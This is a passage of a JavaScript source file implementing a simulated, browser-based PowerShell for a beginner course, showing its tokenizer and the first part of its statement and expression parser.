/*
  pssim.js - a small, SIMULATED PowerShell for practice in the browser.

  It is not real PowerShell. It understands the commands, operators and
  statements used in the Beginner course, runs them against a pretend lab
  machine (LAB-WEB01) with a pretend file system, services, processes and
  certificates, and prints output shaped like Windows PowerShell 5.1.

  Nothing here touches the real computer.
*/
(function (root) {
  'use strict';
  // .NET patterns can start with inline options like (?i), (?s) or (?m). JavaScript wants them as flags.
  var NativeRegExp = /x/.constructor;
  var RegExp = function (p, f) {
    if (typeof p === 'string') {
      var m = /^\(\?([imsx]+)\)/.exec(p);
      if (m) { p = p.slice(m[0].length); f = f || ''; m[1].split('').forEach(function (c) { if (c !== 'x' && f.indexOf(c) < 0) f += c; }); }
    }
    return new NativeRegExp(p, f);
  };
  RegExp.prototype = NativeRegExp.prototype;

  // ======================================================================
  //  Errors
  // ======================================================================
  function PSError(msg, kind) { this.message = msg; this.kind = kind || 'error'; }
  function BreakSignal() {}
  function ContinueSignal() {}
  function ReturnSignal() {}
  function ExitSignal() {}

  // ======================================================================
  //  Tokenizer
  // ======================================================================
  var OPERATORS = ['eq','ne','gt','ge','lt','le','like','notlike','match','notmatch','contains','notcontains',
    'in','notin','replace','and','or','not','join','split','f','is','isnot','ceq','cne','clike','cmatch','ieq','ilike','imatch','xor'];

  function isIdStart(c) { return /[A-Za-z_]/.test(c); }
  function isWordChar(c) { return c !== undefined && /[A-Za-z0-9_\-\\:.*?\/~]/.test(c); }

  function tokenize(src) {
    var toks = [], i = 0, n = src.length;
    function push(t, v, extra) { var o = { t: t, v: v }; if (extra) for (var k in extra) o[k] = extra[k]; toks.push(o); }
    while (i < n) {
      var c = src[i];
      // whitespace
      if (c === ' ' || c === '\t' || c === '\r') { i++; continue; }
      // line continuation
      if (c === '`' && (src[i + 1] === '\n' || (src[i + 1] === '\r' && src[i + 2] === '\n'))) { i += (src[i + 1] === '\r') ? 3 : 2; continue; }
      if (c === '\n') { push('nl', '\n'); i++; continue; }
      // block comment
      if (c === '<' && src[i + 1] === '#') {
        var e = src.indexOf('#>', i + 2), cbody = src.substring(i + 2, e < 0 ? n : e);
        if (/^\s*\.(SYNOPSIS|DESCRIPTION|PARAMETER|EXAMPLE)\b/im.test(cbody)) (toks.helps = toks.helps || []).push({ at: toks.length, text: cbody });
        i = e < 0 ? n : e + 2; continue;
      }
      // line comment
      if (c === '#') { while (i < n && src[i] !== '\n') i++; continue; }
      // here-strings
      if (c === '@' && (src[i + 1] === '"' || src[i + 1] === "'") && (src[i + 2] === '\n' || (src[i + 2] === '\r' && src[i + 3] === '\n'))) {
        var q = src[i + 1], start = src.indexOf('\n', i) + 1;
        var endMark = '\n' + q + '@', end = src.indexOf(endMark, start - 1);
        if (end < 0) throw new PSError('The here-string is missing its closing ' + q + '@ on a line of its own.');
        var body = src.substring(start, end).replace(/\r$/, '');
        push('str', body, { expand: q === '"' });
        i = end + endMark.length; continue;
      }
      // strings
      if (c === "'") {
        var s = '', j = i + 1;
        while (j < n) { if (src[j] === "'") { if (src[j + 1] === "'") { s += "'"; j += 2; continue; } break; } s += src[j]; j++; }
        if (j >= n) throw new PSError('The string is missing the terminator: \'.');
        push('str', s, { expand: false }); i = j + 1; continue;
      }
      if (c === '"') {
        var s2 = '', k = i + 1, depth = 0;
        while (k < n) {
          var ch = src[k];
          if (ch === '`' && k + 1 < n) { s2 += ch + src[k + 1]; k += 2; continue; }
          if (ch === '$' && src[k + 1] === '(') { depth++; s2 += '$('; k += 2; continue; }
          if (depth > 0 && ch === '(') { depth++; }
          if (depth > 0 && ch === ')') { depth--; }
          if (ch === '"' && depth === 0) { if (src[k + 1] === '"') { s2 += '""'; k += 2; continue; } break; }
          s2 += ch; k++;
        }
        if (k >= n) throw new PSError('The string is missing the terminator: ".');
        push('str', s2, { expand: true }); i = k + 1; continue;
      }
      // variables
      if (c === '$' && src[i + 1] === '{') {
        var vb = src.indexOf('}', i + 2);
        if (vb > 0) { push('var', src.substring(i + 2, vb)); i = vb + 1; continue; }
      }
      if (c === '$') {
        if (src[i + 1] === '(') { push('p', '$('); i += 2; continue; }
        var m = /^\$([A-Za-z_][A-Za-z0-9_]*(?::[A-Za-z_][A-Za-z0-9_]*)?|_|\?|\^|\$)/.exec(src.substring(i));
        if (m) { push('var', m[1]); i += m[0].length; continue; }
        throw new PSError('Unexpected character after $.');
      }
      if (c === '@' && src[i + 1] === '(') { push('p', '@('); i += 2; continue; }
      if (c === '@' && src[i + 1] === '{') { push('p', '@{'); i += 2; continue; }
      if (c === '@' && isIdStart(src[i + 1] || '')) { var spm = /^@([A-Za-z_][A-Za-z0-9_]*)/.exec(src.substring(i)); push('splat', spm[1]); i += spm[0].length; continue; }
      // type literal or index bracket
      if (c === '[') {
        var tm = /^\[([A-Za-z][A-Za-z0-9_.]*(?:\[\]|\[(?:\s*[A-Za-z][A-Za-z0-9_.]*(?:\[\])?\s*,?)+\](?:\[\])?)?)\]/.exec(src.substring(i));
        var prev = toks[toks.length - 1];
        var afterValue = prev && (prev.t === 'var' || prev.t === 'str' || prev.t === 'num' || (prev.t === 'p' && (prev.v === ')' || prev.v === ']')) || prev.t === 'word' && prev.member);
        if (tm && !afterValue) { push('type', tm[1]); i += tm[0].length; continue; }
        push('p', '['); i++; continue;
      }
      // numbers
      if (/[0-9]/.test(c)) {
        var nm = /^(0x[0-9a-fA-F]+|[0-9]+(\.[0-9]+)?)(kb|mb|gb|tb)?/i.exec(src.substring(i));
        var after = src[i + nm[0].length];
        if (!(after && /[A-Za-z_\\:]/.test(after)) && !(after === '.' && /[0-9]/.test(src[i + nm[0].length + 1] || ''))) {
          var val = nm[1].indexOf('0x') === 0 ? parseInt(nm[1], 16) : parseFloat(nm[1]);
          var suf = (nm[3] || '').toLowerCase();
          var mult = { kb: 1024, mb: 1048576, gb: 1073741824, tb: 1099511627776 }[suf] || 1;
          push('num', val * mult); i += nm[0].length; continue;
        }
      }
      // .. or ..\path as a command argument (cd ..), not the range operator
      if (c === '.' && src[i + 1] === '.' && toks.length && toks[toks.length - 1].t === 'word' && !toks[toks.length - 1].member && /[\s\\;|)]|^$/.test(src[i + 2] || '')) {
        var w2 = '..'; i += 2;
        while (i < n && isWordChar(src[i])) { w2 += src[i]; i++; }
        push('word', w2); continue;
      }
      // two-char punctuation
      var two = src.substr(i, 2);
      if (two === '..' || two === '::' || two === '+=' || two === '-=' || two === '++' || two === '--' && !/[A-Za-z]/.test(src[i + 2] || '')) {
        push('p', two); i += 2; continue;
      }
      // dash words: -eq, -Name
      if (c === '-' && isIdStart(src[i + 1] || '')) {
        var dm = /^-([A-Za-z_][A-Za-z0-9_]*)(:)?/.exec(src.substring(i));
        push('dash', dm[1], { colon: !!dm[2] }); i += dm[0].length; continue;
      }
      // dynamic member access: $obj.$name
      if (c === '.' && src[i + 1] === '$' && isIdStart(src[i + 2] || '') && i > 0 && !/\s/.test(src[i - 1])) {
        var p3 = toks[toks.length - 1];
        if (p3 && (p3.t === 'var' || (p3.t === 'p' && (p3.v === ')' || p3.v === ']')) || p3.member)) {
          var dvm = /^\.\$([A-Za-z_][A-Za-z0-9_]*)/.exec(src.substring(i));
          push('dynmember', dvm[1]); i += dvm[0].length; continue;
        }
      }
      // quoted member names: $row.'sc-status', $x."system.webServer"
      if (c === '.' && (src[i + 1] === "'" || src[i + 1] === '"') && i > 0 && !/\s/.test(src[i - 1])) {
        var pq = toks[toks.length - 1];
        if (pq && (pq.t === 'var' || pq.t === 'str' || (pq.t === 'p' && (pq.v === ')' || pq.v === ']')) || pq.member)) {
          var qc = src[i + 1], qe = src.indexOf(qc, i + 2);
          if (qe > i + 1) { push('word', src.substring(i + 2, qe), { member: true }); i = qe + 1; continue; }
        }
      }
      // member access after a value: .Name
      if (c === '.' && isIdStart(src[i + 1] || '')) {
        var p2 = toks[toks.length - 1];
        var glued = i > 0 && !/\s/.test(src[i - 1]);
        if (p2 && glued && (p2.t === 'var' || p2.t === 'str' || (p2.t === 'p' && (p2.v === ')' || p2.v === ']')) || p2.member)) {
          var mm = /^\.([A-Za-z_][A-Za-z0-9_]*)/.exec(src.substring(i));
          push('word', mm[1], { member: true }); i += mm[0].length; continue;
        }
      }
      if (c === '/' && toks.length && /[A-Za-z?]/.test(src[i + 1] || '') && ((toks[toks.length - 1].t === 'word' && !toks[toks.length - 1].member) || (/\s/.test(src[i - 1] || '') && (function () { var first = null, second = null; for (var q = toks.length - 1; q >= 0; q--) { var tq = toks[q]; if (tq.t === 'nl' || (tq.t === 'p' && (tq.v === ';' || tq.v === '|' || tq.v === '{' || tq.v === '('))) break; if (tq.t === 'word' && /^\//.test(tq.v)) return true; second = first; first = tq; } if (first && first.v === '&' && second && /\.exe$/i.test(String(second.v))) return true; return !!(first && first.t === 'word' && /(^|\\)(appcmd|dism|robocopy|netsh|auditpol|secedit|certutil|icacls|schtasks|w32tm|sc|labzip-uninstall|[^\\]+\.exe)(\.exe)?$/i.test(first.v)); })()))) {
        var w1 = '';
        while (i < n && isWordChar(src[i])) { w1 += src[i]; i++; }
        push('word', w1); continue;
      }
      if (c === '*') {
        var pw = toks[toks.length - 1], nx = src[i + 1] || '';
        if ((pw && ((pw.t === 'word' && !pw.member) || pw.t === 'dash' || (pw.t === 'p' && pw.v === ','))) || /[A-Za-z0-9.\\*?_]/.test(nx) && !(pw && (pw.t === 'num' || pw.t === 'var' || pw.member || (pw.t === 'p' && (pw.v === ')' || pw.v === ']'))))) {
          var w0 = '';
          while (i < n && isWordChar(src[i])) { w0 += src[i]; i++; }
          push('word', w0); continue;
        }
      }
      if ('(){}[],;|=!+-*/%><&'.indexOf(c) >= 0) {
        if (c === '>' ) { push('p', '>'); i++; continue; }
        push('p', c); i++; continue;
      }
      // barewords (commands, paths, wildcards)
      if (isWordChar(c) || c === '\\') {
        var w = '';
        var appStmt = (function () { var first = null; for (var q = toks.length - 1; q >= 0; q--) { var tq = toks[q]; if (tq.t === 'nl' || (tq.t === 'p' && (tq.v === ';' || tq.v === '|' || tq.v === '{' || tq.v === '('))) break; first = tq; } return !!(first && first.t === 'word' && /(^|\\)(appcmd|dism|netsh|auditpol|secedit|certutil|icacls|schtasks|w32tm|sc|certreq)(\.exe)?$/i.test(first.v)); })();
        while (i < n && (isWordChar(src[i]) || (appStmt && src[i] === '=' && w) || (src[i] === '$' && /[A-Za-z]$/.test(w) && /\\$/.test(w.replace(/[A-Za-z]$/, '')) && (i + 1 >= n || /[\\\s;)|]/.test(src[i + 1]))))) {
          if (src[i] === '.' && src[i + 1] === '.') break;
          w += src[i]; i++;
        }
        push('word', w); continue;
      }
      throw new PSError("Unexpected character '" + c + "'.");
    }
    push('eof', null);
    return toks;
  }

  // ======================================================================
  //  Parser
  // ======================================================================
  function Parser(toks) { this.toks = toks; this.i = 0; }
  Parser.prototype.peek = function (o) { return this.toks[this.i + (o || 0)]; };
  Parser.prototype.next = function () { return this.toks[this.i++]; };
  Parser.prototype.isP = function (v, o) { var t = this.peek(o); return t.t === 'p' && t.v === v; };
  Parser.prototype.expectP = function (v) {
    var t = this.next();
    if (t.t !== 'p' || t.v !== v) throw new PSError("Missing '" + v + "'" + (t.t === 'eof' ? ' at the end of the code.' : " near '" + (t.v || '') + "'."));
    return t;
  };
  Parser.prototype.skipNl = function () { while (this.peek().t === 'nl' || this.isP(';')) this.i++; };
  Parser.prototype.skipNlOnly = function () { while (this.peek().t === 'nl') this.i++; };

  Parser.prototype.parseProgram = function () {
    var stmts = this.parseStatements(null);
    if (this.peek().t !== 'eof') throw new PSError("Unexpected token '" + this.peek().v + "'.");
    return stmts;
  };
  Parser.prototype.parseStatements = function (endP) {
    var stmts = [];
    this.skipNl();
    while (this.peek().t !== 'eof' && !(endP && this.isP(endP))) {
      stmts.push(this.parseStatement());
      this.skipNl();
    }
    return stmts;
  };
  Parser.prototype.parseBlock = function () {
    this.skipNlOnly();
    this.expectP('{');
    var body = this.parseStatements('}');
    this.expectP('}');
    return body;
  };
  Parser.prototype.parseStatement = function () {
    var t = this.peek();
    if (t.t === 'word' && !t.member) {
      var kw = t.v.toLowerCase();
      if (kw === 'if') return this.parseIf();
      if (kw === 'foreach' && this.isP('(', 1)) return this.parseForeach();
      if (kw === 'for' && this.isP('(', 1)) return this.parseFor();
      if (kw === 'while' && this.isP('(', 1)) return this.parseWhile();
      if (kw === 'do' && (this.isP('{', 1))) return this.parseDo();
      if (kw === 'break') { this.next(); return { t: 'break' }; }
      if (kw === 'continue') { this.next(); return { t: 'continue' }; }
      if (kw === 'return') {
        this.next();
        var v = (this.peek().t === 'nl' || this.peek().t === 'eof' || this.isP('}') || this.isP(';')) ? null : this.parsePipeline();
        return { t: 'return', value: v };
      }
      if (kw === 'switch' && (this.isP('(', 1) || this.peek(1).t === 'dash')) return this.parseSwitch();
      if ((kw === 'function' || kw === 'filter') && this.peek(1).t === 'word') return this.parseFunction();
      if (kw === 'param' && this.isP('(', 1)) return this.parseParam();
      if (kw === 'try' && (this.isP('{', 1) || this.peek(1).t === 'nl')) return this.parseTry();
      if (kw === 'throw') {
        this.next();
        var tv = (this.peek().t === 'nl' || this.peek().t === 'eof' || this.isP('}') || this.isP(';')) ? null : this.parsePipeline();
        return { t: 'throw', value: tv };
      }
    }
    if (this.isP('[') && this.peek(1).t === 'word' && /^cmdletbinding$/i.test(this.peek(1).v)) {
      return { t: 'cmdletbinding', attrs: this.parseAttrs() };
    }
    // assignment?
    if (t.t === 'var') {
      var save = this.i;
      var target = this.parsePostfix(this.parsePrimaryVar());
      if (this.isP('=') || this.isP('+=') || this.isP('-=')) {
        var op = this.next().v;
        this.skipNlOnly();
        var val = this.parseStatementValue();
        return { t: 'assign', target: target, op: op, value: val };
      }
      if (this.isP('++') || this.isP('--')) { var o2 = this.next().v; return { t: 'assign', target: target, op: o2 === '++' ? '+=' : '-=', value: { t: 'pipe', elems: [{ t: 'expr', e: { t: 'num', v: 1 } }] } }; }
      this.i = save;
    }
    // typed assignment: [int]$x = 5
    if (t.t === 'type' && this.peek(1).t === 'var') {
      var save2 = this.i; this.next();
      var tgt = this.parsePostfix(this.parsePrimaryVar());
      if (this.isP('=')) { this.next(); this.skipNlOnly(); var v2 = this.parseStatementValue(); return { t: 'assign', target: tgt, op: '=', value: v2, cast: t.v }; }
      this.i = save2;
    }
    return this.parsePipeline();
  };
  Parser.prototype.parseStatementValue = function () {
    var t = this.peek();
    if (t.t === 'word' && !t.member && /^(if|foreach)$/i.test(t.v)) return { t: 'pipe', elems: [{ t: 'stmt', s: this.parseStatement() }] };
    return this.parsePipeline();
  };
  Parser.prototype.parseIf = function () {
    var clauses = [], elseBody = null;
    this.next(); this.expectP('(');
    this.skipNlOnly();
    var cond = this.parsePipeline(); this.skipNlOnly(); this.expectP(')');
    clauses.push({ cond: cond, body: this.parseBlock() });
    for (;;) {
      var save = this.i; this.skipNlOnly();
      var t = this.peek();
      if (t.t === 'word' && /^elseif$/i.test(t.v)) {
        this.next(); this.expectP('('); this.skipNlOnly(); var c2 = this.parsePipeline(); this.skipNlOnly(); this.expectP(')');
        clauses.push({ cond: c2, body: this.parseBlock() }); continue;
      }
      if (t.t === 'word' && /^else$/i.test(t.v)) { this.next(); elseBody = this.parseBlock(); break; }
      this.i = save; break;
    }
    return { t: 'if', clauses: clauses, elseBody: elseBody };
  };
  Parser.prototype.parseSwitch = function () {
    this.next();
    var flags = {};
    while (this.peek().t === 'dash') flags[this.next().v.toLowerCase()] = true;
    this.expectP('('); this.skipNlOnly(); var value = this.parsePipeline(); this.skipNlOnly(); this.expectP(')');
    this.skipNlOnly(); this.expectP('{');
    var clauses = [], def = null;
    this.skipNl();
    while (!this.isP('}')) {
      var pk = this.peek();
      if (pk.t === 'word' && !pk.member && pk.v.toLowerCase() === 'default') { this.next(); def = this.parseBlock(); }
      else { var pat = this.parsePrimary(); clauses.push({ pat: pat, body: this.parseBlock() }); }
      this.skipNl();
    }
    this.expectP('}');
    return { t: 'switch', flags: flags, value: value, clauses: clauses, def: def };
  };

  // ---- attributes, like [Parameter(Mandatory)] or [ValidateSet('A','B')] ----
  Parser.prototype.isAttrStart = function () {
    return this.isP('[') && this.peek(1).t === 'word' && !this.peek(1).member && this.isP('(', 2);
  };
  Parser.prototype.parseAttrs = function () {
    var attrs = [];
    for (;;) {
      this.skipNlOnly();
      if (!this.isAttrStart()) break;
      this.next();
      var name = this.next().v;
      this.expectP('(');
      var at = { name: name.toLowerCase(), named: {}, pos: [] };
      this.skipNlOnly();
      while (!this.isP(')')) {
        var t = this.peek();
        if (t.t === 'word' && !t.member && (this.isP('=', 1) || this.isP(',', 1) || this.isP(')', 1) || this.peek(1).t === 'nl')) {
          this.next();
          if (this.isP('=')) { this.next(); this.skipNlOnly(); at.named[t.v.toLowerCase()] = this.parseRange(); }
          else at.named[t.v.toLowerCase()] = { t: 'bool', v: true };
        } else {
          var st = this.i, ex = this.parseRange();
          if (ex.t === 'sb') ex.text = this.toks.slice(st + 1, this.i - 1).map(function (tk) { return tk.t === 'var' ? '$' + tk.v : tk.t === 'str' ? (tk.expand ? '"' + tk.v + '"' : "'" + tk.v + "'") : tk.t === 'dash' ? '-' + tk.v : tk.t === 'nl' ? '' : tk.v; }).join(' ').replace(/\s+/g, ' ').trim();
          at.pos.push(ex);
        }
        this.skipNlOnly();
        if (this.isP(',')) { this.next(); this.skipNlOnly(); }
      }
      this.expectP(')'); this.expectP(']');
      attrs.push(at);
    }
    return attrs;
  };
  Parser.prototype.parseFunction = function () {
    var fnStart = this.i;
    var kw = this.next().v.toLowerCase();
    var nameTok = this.next();
    var fn = { t: 'funcdef', name: nameTok.v, filter: kw === 'filter', attrs: [], params: [], body: null, blocks: null };
    this.skipNlOnly();
    if (this.isP('(')) { var pp = this.parseParamList(); fn.params = pp; }
    this.skipNlOnly();
    this.expectP('{');
    this.skipNl();
    fn.attrs = this.parseAttrs();
    this.skipNl();
    if (this.peek().t === 'word' && /^param$/i.test(this.peek().v) && this.isP('(', 1)) { this.next(); fn.params = this.parseParamList(); }
    fn.params.forEach(function (pr) { if (pr.type && /^switch$/i.test(pr.type)) USER_SWITCHES[pr.name.toLowerCase()] = true; });
    this.skipNl();
    var pk = this.peek();
    if (pk.t === 'word' && /^(begin|process|end)$/i.test(pk.v) && this.isP('{', 1)) {
      fn.blocks = {};
      while (this.peek().t === 'word' && /^(begin|process|end)$/i.test(this.peek().v) && this.isP('{', 1)) {
        var bn = this.next().v.toLowerCase();
        fn.blocks[bn] = this.parseBlock();
        this.skipNl();
      }
      this.expectP('}');
    } else {
      fn.body = this.parseStatements('}');
      this.expectP('}');
    }
    var helps = (this.toks.helps || []), endI = this.i, toksRef = this.toks;
    var inside = helps.filter(function (h) { return h.at > fnStart && h.at < endI; })[0];
    var before = helps.filter(function (h) { if (h.at > fnStart) return false; for (var q = h.at; q < fnStart; q++) if (toksRef[q].t !== 'nl') return false; return true; }).pop();
    if (inside || before) fn.help = (inside || before).text;
    return fn;
  };
  Parser.prototype.parseParamList = function () {
    this.expectP('(');
    var params = [];
    this.skipNl();
    while (!this.isP(')')) {
      var type = null, attrs = [];
      for (;;) {
        this.skipNl();
        if (this.isAttrStart()) { attrs = attrs.concat(this.parseAttrs()); continue; }
        if (this.peek().t === 'type') { type = this.next().v; continue; }
        if (this.isP('[')) { // a type with brackets the tokenizer didn't catch
          var depth = 0, tx = '';
          do { var tk = this.next(); if (tk.t === 'p' && tk.v === '[') depth++; if (tk.t === 'p' && tk.v === ']') depth--; if (tk.t === 'eof') throw new PSError("Missing ']' in the param block."); if (depth > 0 && !(tk.t === 'p' && tk.v === '[' && depth === 1)) tx += tk.v; } while (depth > 0);
          type = tx; continue;
        }
        break;
      }
      var v = this.next();
      if (v.t !== 'var') throw new PSError('Each entry in param() needs a variable, like [int]$Days = 30.');
      var dflt = null;
      if (this.isP('=')) { this.next(); this.skipNlOnly(); dflt = this.parseRange(); }
      params.push({ name: v.v, type: type, dflt: dflt, attrs: attrs });
      this.skipNl();
      if (this.isP(',')) { this.next(); this.skipNl(); }
    }
    this.expectP(')');
    return params;
  };
  Parser.prototype.parseTry = function () {
    this.next();
    var tr = { t: 'try', body: this.parseBlock(), catches: [], fin: null };
    for (;;) {
      var save = this.i; this.skipNlOnly();
      var t = this.peek();
      if (t.t === 'word' && /^catch$/i.test(t.v)) {
        this.next();
        var types = [];
        this.skipNlOnly();
        while (this.peek().t === 'type' || this.isP('[')) {
          if (this.peek().t === 'type') types.push(this.next().v);
          else { var depth = 0, tx = ''; do { var tk = this.next(); if (tk.t === 'p' && tk.v === '[') depth++; else if (tk.t === 'p' && tk.v === ']') depth--; else tx += tk.v; } while (depth > 0); types.push(tx); }
          this.skipNlOnly();
          if (this.isP(',')) { this.next(); this.skipNlOnly(); }
        }
        tr.catches.push({ types: types, body: this.parseBlock() });
        continue;
      }
      if (t.t === 'word' && /^finally$/i.test(t.v)) { this.next(); tr.fin = this.parseBlock(); break; }
      this.i = save; break;
    }
    if (!tr.catches.length && !tr.fin) throw new PSError('The Try statement is missing its Catch or Finally block.');
    return tr;
  };
  Parser.prototype.parseParam = function () {
    this.next();
    return { t: 'param', params: this.parseParamList() };
  };
  Parser.prototype.parseParamOld = function () {
    this.next(); this.expectP('(');
    var params = [];
    this.skipNl();
    while (!this.isP(')')) {
      var type = null;
      while (this.peek().t === 'type' || this.isP('[')) {
        if (this.peek().t === 'type') { type = this.next().v; this.skipNl(); continue; }
        var depth = 0;
        do { var tk = this.next(); if (tk.t === 'p' && tk.v === '[') depth++; if (tk.t === 'p' && tk.v === ']') depth--; if (tk.t === 'eof') throw new PSError("Missing ']' in the param block."); } while (depth > 0);
        this.skipNl();
      }
      var v = this.next();
      if (v.t !== 'var') throw new PSError('Each entry in param() needs a variable, like [int]$Days = 30.');
      var dflt = null;
      if (this.isP('=')) { this.next(); this.skipNlOnly(); dflt = this.parseRange(); }
      params.push({ name: v.v, type: type, dflt: dflt });
      this.skipNl();
      if (this.isP(',')) { this.next(); this.skipNl(); }
    }
    this.expectP(')');
    return { t: 'param', params: params };
  };
  Parser.prototype.parseForeach = function () {
    this.next(); this.expectP('(');
    var v = this.next(); if (v.t !== 'var') throw new PSError('foreach needs a variable, like foreach ($item in $list).');
    var inw = this.next(); if (inw.t !== 'word' || inw.v.toLowerCase() !== 'in') throw new PSError("Missing 'in' in the foreach statement.");
    var coll = this.parsePipeline(); this.expectP(')');
    return { t: 'foreach', v: v.v, coll: coll, body: this.parseBlock() };
  };
  Parser.prototype.parseFor = function () {
    this.next(); this.expectP('(');
    var init = this.isP(';') ? null : this.parseStatement(); this.expectP(';');
    var cond = this.isP(';') ? null : this.parsePipeline(); this.expectP(';');
    var step = this.isP(')') ? null : this.parseStatement(); this.expectP(')');
    return { t: 'for', init: init, cond: cond, step: step, body: this.parseBlock() };
  };
  Parser.prototype.parseWhile = function () {
    this.next(); this.expectP('('); var cond = this.parsePipeline(); this.expectP(')');
    return { t: 'while', cond: cond, body: this.parseBlock() };
  };
  Parser.prototype.parseDo = function () {
    this.next(); var body = this.parseBlock(); this.skipNlOnly();
    var w = this.next(); var until = /^until$/i.test(w.v);
    if (!/^(until|while)$/i.test(w.v)) throw new PSError('do needs a while or until after its block.');
    this.expectP('('); var cond = this.parsePipeline(); this.expectP(')');
    return { t: 'do', body: body, cond: cond, until: until };
  };

  Parser.prototype.parsePipeline = function () {
    var elems = [this.parsePipeElem()];
    while (this.isP('|')) { this.next(); this.skipNlOnly(); elems.push(this.parsePipeElem()); }
    var redirect = null;
    if (this.isP('>')) { this.next(); redirect = this.parseCmdValue(); }
    return { t: 'pipe', elems: elems, redirect: redirect };
  };
  Parser.prototype.parsePipeElem = function () {
    var t = this.peek();
    if (t.t === 'word' && !t.member) return this.parseCommand();
    if (t.t === 'p' && t.v === '&') {
      this.next();
      var nx = this.peek();
      if (nx.t === 'var' || (nx.t === 'p' && nx.v === '(')) { var ce = this.parsePostfix(this.parsePrimary()); var cc = this.parseCommand({ t: 'word', v: '&' }); cc.callee = ce; return cc; }
      return this.parseCommand();
    }
    if (t.t === 'p' && (t.v === '%' || t.v === '?')) { this.next(); return this.parseCommand({ t: 'word', v: t.v === '%' ? 'ForEach-Object' : 'Where-Object' }); }
    return { t: 'expr', e: this.parseExpr() };
  };

  var SWITCHES = ('codesigningcert recurse force file directory whatif confirm descending quiet unique autosize notypeinformation sum average maximum minimum ' +
    'full examples online passthru verbose leaf parent wildcard regex showwindow detailed raw append casesensitive allmatches nonewline ' +
    'list asjob simplematch notmatch exact any wrap hidetableheaders').split(' ');
  var USER_SWITCHES = {};
  function isSwitch(name) { var l = name.toLowerCase(); return SWITCHES.indexOf(l) >= 0 || !!USER_SWITCHES[l]; }

  Parser.prototype.atArgEnd = function () {
    var t = this.peek();
    return t.t === 'eof' || t.t === 'nl' || (t.t === 'p' && (t.v === '|' || t.v === ';' || t.v === ')' || t.v === '}' || t.v === '>'));
  };
  Parser.prototype.parseCommand = function (nameTok) {
    var nt = nameTok || this.next();
    var cmd = { t: 'cmd', name: nt.v, args: [] };
    while (!this.atArgEnd()) {
      var t = this.peek();
      if (t.t === 'splat') { this.next(); cmd.args.push({ name: null, splat: t.v, value: null }); continue; }
      if (t.t === 'dash') {
        this.next();
        var pname = t.v;
        if (t.colon) { cmd.args.push({ name: pname, value: this.parseCmdValue() }); continue; }
        if (isSwitch(pname) || this.atArgEnd() || this.peek().t === 'dash') { cmd.args.push({ name: pname, value: { t: 'bool', v: true } }); continue; }
        cmd.args.push({ name: pname, value: this.parseCmdValue() });
        continue;
      }
      cmd.args.push({ name: null, value: this.parseCmdValue() });
    }
    return cmd;
  };
  Parser.prototype.parseCmdValueOne = function () {
    var t = this.peek();
    if (t.t === 'word' && !t.member) { this.next(); return { t: 'str', v: t.v, expand: false, bare: true }; }
    if (t.t === 'p' && t.v === '-' && this.peek(1).t === 'num') { this.next(); var nn = this.next(); return { t: 'num', v: -nn.v }; }
    var e = this.parsePostfix(this.parsePrimary());
    if (this.isP('..')) { this.next(); var r = this.parsePostfix(this.parsePrimary()); e = { t: 'range', a: e, b: r }; }
    return e;
  };
  Parser.prototype.parseCmdValue = function () {
    var first = this.parseCmdValueOne();
    if (!this.isP(',')) return first;
    var items = [first];
    while (this.isP(',')) { this.next(); this.skipNlOnly(); items.push(this.parseCmdValueOne()); }
    return { t: 'array', items: items };
  };

  // ---- expressions ----
  var CMP = ['eq','ne','gt','ge','lt','le','like','notlike','match','notmatch','contains','notcontains','in','notin','replace','is','isnot','split','join',
    'ceq','cne','clike','cmatch','ieq','ilike','imatch'];
  Parser.prototype.parseExpr = function () { return this.parseOr(); };
  Parser.prototype.isDash = function (names) { var t = this.peek(); return t.t === 'dash' && names.indexOf(t.v.toLowerCase()) >= 0; };
  Parser.prototype.parseOr = function () {
    var l = this.parseAnd();
    while (this.isDash(['or', 'xor'])) { var op = this.next().v.toLowerCase(); this.skipNlOnly(); l = { t: 'bin', op: op, l: l, r: this.parseAnd() }; }
    return l;
  };
  Parser.prototype.parseAnd = function () {
    var l = this.parseNot();
    while (this.isDash(['and'])) { this.next(); this.skipNlOnly(); l = { t: 'bin', op: 'and', l: l, r: this.parseNot() }; }
    return l;
  };
  Parser.prototype.parseNot = function () {
    if (this.isDash(['not'])) { this.next(); return { t: 'not', e: this.parseNot() }; }
    if (this.isP('!')) { this.next(); return { t: 'not', e: this.parseNot() }; }
    return this.parseCmp();
  };
  Parser.prototype.parseCmp = function () {
    var l = this.parseFormat();
    while (this.isDash(CMP)) {
      var op = this.next().v.toLowerCase(); this.skipNlOnly();
      if (op === 'replace') {
        var a = this.parseFormat(), b = { t: 'str', v: '', expand: false };
        if (a.t === 'array' && a.items.length === 2) { b = a.items[1]; a = a.items[0]; }
        else if (this.isP(',')) { this.next(); b = this.parseFormat(); }
        l = { t: 'bin', op: 'replace', l: l, r: a, r2: b }; continue;
      }
      l = { t: 'bin', op: op, l: l, r: this.parseFormat() };
    }
    return l;
  };
  Parser.prototype.parseFormat = function () {
    var l = this.parseComma();
    while (this.isDash(['f'])) { this.next(); this.skipNlOnly(); l = { t: 'bin', op: 'f', l: l, r: this.parseComma() }; }
    return l;
  };
  Parser.prototype.parseComma = function () {
    var first = this.parseRange();
    if (!this.isP(',')) return first;
    var items = [first];
    while (this.isP(',')) { this.next(); this.skipNlOnly(); items.push(this.parseRange()); }
    return { t: 'array', items: items };
  };
  Parser.prototype.parseRange = function () {
    var l = this.parseAdd();
    if (this.isP('..')) { this.next(); l = { t: 'range', a: l, b: this.parseAdd() }; }
    return l;
  };
  Parser.prototype.parseAdd = function () {
    var l = this.parseMul();
    while (this.isP('+') || this.isP('-')) { var op = this.next().v; this.skipNlOnly(); l = { t: 'bin', op: op, l: l, r: this.parseMul() }; }
    return l;
  };
  Parser.prototype.parseMul = function () {
    var l = this.parseUnary();
    while (this.isP('*') || this.isP('/') || this.isP('%')) { var op = this.next().v; this.skipNlOnly(); l = { t: 'bin', op: op, l: l, r: this.parseUnary() }; }
    return l;
  };
  Parser.prototype.parseUnary = function () {
    if (this.isP('-')) { this.next(); return { t: 'neg', e: this.parseUnary() }; }
    if (this.isP('!')) { this.next(); return { t: 'not', e: this.parseUnary() }; }
    if (this.peek().t === 'type' && !this.isP('::', 1)) {
      var nxt = this.peek(1);
      if (nxt.t === 'eof' || nxt.t === 'nl' || nxt.t === 'dash' || (nxt.t === 'p' && /^(\)|;|\}|\||,|\])$/.test(nxt.v))) return { t: 'typelit', type: this.next().v };
      var ty = this.next().v;
      return { t: 'cast', type: ty, e: this.parseUnary() };
    }
    return this.parsePostfix(this.parsePrimary());
  };
  Parser.prototype.parsePrimaryVar = function () { var t = this.next(); return { t: 'var', name: t.v }; };
  Parser.prototype.parsePrimary = function () {
